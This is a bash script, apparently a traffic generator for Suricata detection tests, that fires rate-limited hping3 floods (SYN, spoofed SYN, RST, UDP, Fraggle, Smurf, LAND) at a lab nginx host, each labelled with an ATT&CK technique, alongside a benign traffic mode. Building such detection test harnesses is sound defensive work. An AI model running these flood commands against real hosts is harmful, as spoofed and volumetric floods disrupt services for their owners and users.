#!/bin/bash
# Lab-only DoS traffic generator for Suricata detection tests. Runs real hping3 flood modes at a
# low, capture-safe rate against one lab-internal nginx victim (198.51.100.2). Exits 0 on success.
set -u
MODE="${1:?mode}"; V="${2:?victim}"
sleep 2
R="-i u3000"          # ~333 packets/s, well under capture-drop threshold
case "$MODE" in
  syn)      hping3 -c 300 $R -S -p 80 "$V" || true ;;                    # T1499.001 hping3 SYN flood
  msfsyn)   hping3 -c 300 $R -S -p 80 --rand-source "$V" || true ;;      # T1499.001 Metasploit-style spoofed SYN flood (emulator)
  synack)   hping3 -c 300 $R -SA -p 80 "$V" || true ;;                   # T1499.002 SYN-ACK reflection payload
  rst)      hping3 -c 300 $R -R  -p 80 "$V" || true ;;                   # T1499.002 RST/connection-reset flood
  udpflood) hping3 -c 300 $R --udp -p 80 "$V" || true ;;                 # T1498.001 hping3 UDP flood
  fraggle)  hping3 -c 300 $R --udp -p 19 "$V" || true ;;                 # T1498.002 Fraggle: UDP flood to chargen/19
  smurf)    hping3 -c 300 $R --icmp "$V" || true ;;                      # T1498.002 Smurf: ICMP echo-request flood
  land)     hping3 -c 60  -i u20000 -S -a "$V" -s 80 -k -p 80 "$V" || true ;;  # T1499.001 LAND: src==dst ip/port
  benign)
     for i in $(seq 1 6); do curl -s -o /dev/null --max-time 3 "http://$V/" ; sleep 1 ; done
     hping3 -c 3 -i u200000 --icmp "$V" >/dev/null 2>&1 || true   # a few normal pings
     ;;
  *) echo "unknown mode $MODE" >&2; exit 2 ;;
esac
echo "flood_driver mode=$MODE done"
exit 0
